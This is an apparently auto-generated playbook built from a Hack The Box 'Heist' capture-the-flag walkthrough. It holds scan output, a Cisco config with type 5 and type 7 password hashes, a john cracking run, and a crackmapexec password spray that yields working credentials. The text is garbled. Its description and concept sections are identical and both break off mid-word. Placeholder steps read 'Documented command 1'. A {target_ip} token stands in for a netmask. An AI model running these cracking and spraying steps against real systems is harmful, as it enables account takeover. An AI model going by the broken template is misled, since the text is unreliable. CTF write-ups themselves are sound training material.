# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C76F3537D9062D56`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Heist/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Heist/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** 

## Description

1,Recon Page check There is a login page, but we did not have any valid credit. To be honest, I can also find the login button is not working and it would not redirect us to the other pages or give us any error messages. But we can get something interesting from login as guest There are online tools to crack type 7 hashes http://www.firewall.cx/cisco-technical-knowledgebase/cisco-routers/358-cisco-type7-password-crack.html Then we can get $uperP@ssword and Q4)sJu\Y8qz*A3?d port 445 Then we get the result SupportDesk\hazard:stealth1agent IPC$ is a share used for interprocess communications. Typically IPC$ is known for accecpting null (unauthenticated) sessions, but in this case, I needed credentials to read from it. I took these new user names and my list of passwords, and I used Evil-WinRM to try connecting as each with different passwords. When I got to chase / ‘Q4)sJu\Y8qz*A3?d’, it co

## Concept

1,Recon Page check There is a login page, but we did not have any valid credit. To be honest, I can also find the login button is not working and it would not redirect us to the other pages or give us any error messages. But we can get something interesting from login as guest There are online tools to crack type 7 hashes http://www.firewall.cx/cisco-technical-knowledgebase/cisco-routers/358-cisco-type7-password-crack.html Then we can get $uperP@ssword and Q4)sJu\Y8qz*A3?d port 445 Then we get the result SupportDesk\hazard:stealth1agent IPC$ is a share used for interprocess communications. Typically IPC$ is known for accecpting null (unauthenticated) sessions, but in this case, I needed credentials to read from it. I took these new user names and my list of passwords, and I used Evil-WinRM to try connecting as each with different passwords. When I got to chase / ‘Q4)sJu\Y8qz*A3?d’, it co

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

file, john, smbclient, crackmapexec, impacket, evil-winrm

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT      STATE SERVICE       VERSION
80/tcp    open  http          Microsoft IIS httpd 10.0
| http-methods: 
|_  Potentially risky methods: TRACE
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
|_http-server-header: Microsoft-IIS/10.0
| http-title: Support Login Page
|_Requested resource was login.php
135/tcp   open  msrpc         Microsoft Windows RPC
445/tcp   open  microsoft-ds?
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49669/tcp open  msrpc         Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2024-12-18T14:05:48
|_  start_date: N/A
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled but not required

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
version 12.2
no service pad
service password-encryption
!
isdn switch-type basic-5ess
!
hostname ios-1
!
security passwords min-length 12
enable secret 5 $1$pdQG$o8nrSzsGXeaduXrjlvKc91
!
username rout3r password 7 0242114B0E143F015F5D1E161713
username admin privilege 15 password 7 02375012182C1A1D751618034F36415408
!
!
ip ssh authentication-retries 5
ip ssh version 2
!
!
router bgp 100
 synchronization
 bgp log-neighbor-changes
 bgp dampening
 network 192.168.0.0Â mask {target_ip}
 timers bgp 3 9
 redistribute connected
!
ip classless
ip route 0.0.0.0 0.0.0.0 {target_ip}
!
!
access-list 101 permit ip any any
dialer-list 1 protocol ip list 101
!
no ip http server
no ip http secure-server
!
line vty 0 4
 session-timeout 600
 authorization exec SSH
 transport input ssh

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
enable secret 5 $1$pdQG$o8nrSzsGXeaduXrjlvKc91	Cisco Type 5
salted md5

username rout3r password 7 0242114B0E143F015F5D1E161713
username admin privilege 15 password 7 02375012182C1A1D751618034F36415408
Cisco Type 7
Custom, reversible

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
root@kali# /opt/john/run/john --wordlist=/usr/share/wordlists/rockyou.txt level5_hash                                                                                                      
Using default input encoding: UTF-8
Loaded 1 password hash (md5crypt, crypt(3) $1$ [MD5 256/256 AVX2 8x3])
Will run 3 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
stealth1agent    (?)
1g 0:00:00:15 DONE (2019-08-20 19:54) 0.06631g/s 232443p/s 232443c/s 232443C/s steaua17..steall3
Use the "--show" option to display all of the cracked passwords reliably
Session completed

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
root@kali# cat passwords 
stealth1agent
$uperP@ssword
Q4)sJu\Y8qz*A3?d
root@kali# cat users 
rout3r
admin
hazard

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
smbclient -L //{target_ip}
Password for [WORKGROUP\wither]:
session setup failed: NT_STATUS_ACCESS_DENIED

But the guest account could not access.

I would use the before passwords and usernames to crack them.

crackmapexec smb {target_ip} -u usernames -p passwords

SMB         {target_ip}    445    SUPPORTDESK      [*] Windows 10 / Server 2019 Build 17763 x64 (name:SUPPORTDESK) (domain:SupportDesk) (signing:False) (SMBv1:False)
SMB         {target_ip}    445    SUPPORTDESK      [-] SupportDesk\rout3r:stealth1agent STATUS_LOGON_FAILURE
SMB         {target_ip}    445    SUPPORTDESK      [-] SupportDesk\rout3r:$uperP@ssword STATUS_LOGON_FAILURE
SMB         {target_ip}    445    SUPPORTDESK      [-] SupportDesk\rout3r:Q4)sJu\Y8qz*A3?d STATUS_LOGON_FAILURE
SMB         {target_ip}    445    SUPPORTDESK      [-] SupportDesk\admin:stealth1agent STATUS_LOGON_FAILURE
SMB         {target_ip}    445    SUPPORTDESK      [-] SupportDesk\admin:$uperP@ssword STATUS_LOGON_FAILURE
SMB         {target_ip}    445    SUPPORTDESK      [-] SupportDesk\admin:Q4)sJu\Y8qz*A3?d STATUS_LOGON_FAILURE
SMB         {target_ip}    445    SUPPORTDESK      [+] SupportDesk\hazard:stealth1agent
```

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Heist/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Heist/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
